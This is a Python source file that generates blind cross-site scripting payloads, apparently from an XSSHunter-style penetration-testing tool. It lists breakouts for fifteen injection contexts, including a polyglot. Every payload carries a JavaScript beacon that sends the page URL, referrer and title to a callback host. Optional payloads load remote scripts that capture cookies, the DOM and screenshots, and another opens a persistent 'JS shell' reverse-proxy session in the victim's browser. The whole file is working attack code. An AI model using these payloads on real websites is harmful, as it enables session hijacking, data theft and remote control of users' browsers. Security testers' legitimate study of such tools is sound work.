"""Context-aware blind XSS payload generation.

Each generated payload:
  - beacons to a per-field host: <session-prefix><field-token>.<server>
    -> identifies the INJECTION POINT even on DNS-only callbacks.
  - when the context allows HTTP, also exfils location.href / referrer / title
    -> identifies the EXECUTION POINT (the vulnerable rendered URL).

Multiple contexts are provided because the same input reflected in a
different sink needs a different breakout. Spraying several raises the
true-positive rate.
"""

import random
import string

_TOK = string.ascii_lowercase + string.digits


def make_token(n=8):
    return "".join(random.choice(_TOK) for _ in range(n))


# The JS beacon exfils the *execution* URL back through the HTTP path.
# %(h)s = per-field host.  Kept compact & attribute-quote-agnostic.
def _beacon(h):
    return (
        "new Image().src='//%(h)s/e?u='+"
        "encodeURIComponent(location.href)+'&r='+"
        "encodeURIComponent(document.referrer)+'&t='+"
        "encodeURIComponent(document.title)" % {"h": h}
    )


# Each entry: (context_key, human_label, template)
# Template uses %(h)s host and %(b)s beacon-js placeholders.
_TEMPLATES = [
    ("html_body", "HTML body / text node",
     "<script>%(b)s</script>"),

    ("img_onerror", "HTML body (script-src blocked, use event handler)",
     "<img src=x onerror=\"%(b)s\">"),

    ("svg_onload", "HTML body (SVG vector)",
     "<svg onload=\"%(b)s\">"),

    ("attr_double", "Inside a double-quoted attribute",
     "\"><img src=x onerror=\"%(b)s\">"),

    ("attr_single", "Inside a single-quoted attribute",
     "'><img src=x onerror='%(b)s'>"),

    ("attr_unquoted", "Inside an unquoted attribute",
     " onmouseover=\"%(b)s\" x="),

    ("js_string_dq", "Inside a JS double-quoted string",
     "\";%(b)s;//"),

    ("js_string_sq", "Inside a JS single-quoted string",
     "';%(b)s;//"),

    ("js_template", "Inside a JS template literal / backtick",
     "`;%(b)s;//"),

    ("script_close", "Between <script> tags (break out)",
     "</script><script>%(b)s</script>"),

    ("href_js", "Inside an href/src attribute (javascript: URI)",
     "javascript:%(b)s"),

    ("markdown", "Markdown image sink",
     "![x](//%(h)s/m)"),

    ("iframe_srcdoc", "Attribute that becomes iframe/srcdoc",
     "\"><iframe srcdoc=\"&lt;script&gt;%(b)s&lt;/script&gt;\">"),

    ("dns_only", "DNS-only beacon (script/img blocked, WAF-heavy)",
     "<script src=//%(h)s/s.js></script>"),

    ("polyglot", "Multi-context polyglot (one payload, many sinks)",
     "jaVasCript:/*-/*`/*\\`/*'/*\"/**/(/* */oNcliCk=%(b)s )//"
     "%%0D%%0A%%0D%%0A//</stYle/</titLe/</teXtarEa/</scRipt/--!>"
     "\\x3csVg/<sVg/oNloAd=%(b)s//>"),
]


def contexts():
    return [{"key": k, "label": lbl} for k, lbl, _ in _TEMPLATES]


def _capture_payload(host, token, collector_url):
    """XSSHunter-style: also load our probe.js to grab screenshot + DOM.
    Beacons to interact.sh (host) AND loads the heavy collector probe."""
    probe = f"{collector_url.rstrip('/')}/probe.js?t={token}"
    return (f"<img src=x onerror=\"{_beacon(host)}\">"
            f"<script src=\"{probe}\"></script>")


def build(host_for_token, collector_url=None):
    """Generate one payload per context, each with a fresh field token.

    host_for_token: callable(token) -> per-field callback host.
    collector_url:  optional public base URL of THIS tool's collector; when set,
                    a 'capture' payload (screenshot + DOM) is added.
    Returns list of dicts: {token, context, label, host, payload}.
    """
    out = []
    for key, label, tmpl in _TEMPLATES:
        token = make_token()
        host = host_for_token(token)
        payload = tmpl % {"h": host, "b": _beacon(host)}
        out.append({
            "token": token, "context": key, "label": label,
            "host": host, "payload": payload,
        })
    if collector_url:
        token = make_token()
        host = host_for_token(token)
        out.append({
            "token": token, "context": "capture",
            "label": "Full capture (screenshot + DOM + cookies)",
            "host": host,
            "payload": _capture_payload(host, token, collector_url),
        })
        # Persistent live-session agent (reverse proxy / JS shell)
        token = make_token()
        host = host_for_token(token)
        base = collector_url.rstrip("/")
        out.append({
            "token": token, "context": "session",
            "label": "Persistent session (live reverse proxy / JS shell)",
            "host": host,
            "payload": (f"<img src=x onerror=\"{_beacon(host)}\">"
                        f"<script src=\"{base}/agent.js?t={token}\"></script>"),
        })
    return out


def build_for_context(host_for_token, context_key):
    for key, label, tmpl in _TEMPLATES:
        if key == context_key:
            token = make_token()
            host = host_for_token(token)
            return {
                "token": token, "context": key, "label": label,
                "host": host, "payload": tmpl % {"h": host, "b": _beacon(host)},
            }
    return None
